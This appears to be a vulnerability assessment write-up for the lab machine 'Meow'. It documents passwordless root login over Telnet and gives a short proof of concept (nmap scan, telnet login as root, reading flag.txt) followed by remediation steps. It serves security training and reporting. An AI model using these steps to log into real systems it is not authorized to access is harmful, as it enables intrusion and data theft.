# 🛡️ VAPT Report — Meow (Telnet Misconfiguration)

**Target Host:** `10.129.155.199` (Meow)  
**Operating System:** Linux (Ubuntu)  
**Vulnerability:** Passwordless Root Login via Telnet  
**Severity:** Critical (CVSS: 9.8)  
**Status:** Open  

---

## 1. Executive Summary
During the security test on `10.129.155.199`, an old remote login service called **Telnet (TCP port 23)** was found open. The system allowed anyone to log in as the **root (admin)** user without a password. This gives an attacker full control over the server.

---

## 2. Technical Finding Details

* **Affected Service:** Telnet (`Linux telnetd`)
* **Affected Port:** `23/tcp`
* **Risk Level:** Critical
* **Root Cause:** Telnet is enabled instead of SSH, and the `root` account does not require a password.

---

## 3. Impact
Because the `root` account has no password, any attacker on the network can:
* Read, change, or delete all files on the server.
* Steal sensitive data (such as `flag.txt` or user credentials).
* Take full control of the machine and use it to attack other systems.
* See login data in plain text because Telnet does not encrypt traffic.

---

## 4. Proof of Concept (PoC)

**Step 1 — Confirm Port 23 (Telnet) is Open:**
```bash
nmap -sV -sC 10.129.155.199
```
*(Result: `23/tcp open telnet Linux telnetd`)*

**Step 2 — Log in as `root` Without a Password:**
```bash
telnet 10.129.155.199
```
```text
Meow login: root
Last login: Sat Nov 28 06:16:01 UTC 2026 on pts/0
root@Meow:~#
```

**Step 3 — Confirm Full Admin Access:**
```bash
ls
cat flag.txt
```
*(Result: Successfully read the restricted root flag file.)*

---

## 5. Remediation (How to Fix)
1. **Disable Telnet:** Turn off port 23 and use **SSH (port 22)** for encrypted remote logins.
2. **Block Direct Root Login:** Do not allow the `root` user to log in directly. Use a normal user account with `sudo` instead.
3. **Require Strong Passwords:** Set a strong password (or use SSH keys) for all accounts on the server.
